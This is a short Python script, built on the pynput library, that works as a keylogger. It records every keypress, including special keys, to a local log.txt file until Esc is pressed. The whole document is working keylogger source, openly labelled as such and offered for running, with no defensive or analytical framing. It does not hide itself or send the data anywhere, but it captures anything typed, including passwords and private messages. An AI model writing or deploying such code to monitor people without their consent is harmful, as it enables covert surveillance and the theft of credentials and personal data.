import pynput
from pynput.keyboard import Key, Listener

# Path to the file where keys will be logged
log_file = "log.txt"

def write_to_file(key):
    # Convert the key to a string format
    key_data = str(key)
    
    # Clean up formatting for special keys to make the log readable
    if key_data == "Key.space":
        key_data = " "
    elif key_data == "Key.enter":
        key_data = "\n"
    elif "Key." in key_data:
        key_data = f" [{key_data.split('.')[1]}] "
    else:
        # Remove the extra single quotes around normal characters (e.g., 'a' -> a)
        key_data = key_data.replace("'", "")

    # Open the log file in append mode and save the keystroke
    with open(log_file, "a") as f:
        f.write(key_data)

def on_release(key):
    # Optional: Stop the keylogger if the Escape key is pressed
    if key == Key.esc:
        print("\nStopping keylogger...")
        return False

# Setup the listener to monitor keyboard events
with Listener(on_press=write_to_file, on_release=on_release) as listener:
    print("Keylogger is running... Press 'Esc' to stop.")
    listener.join()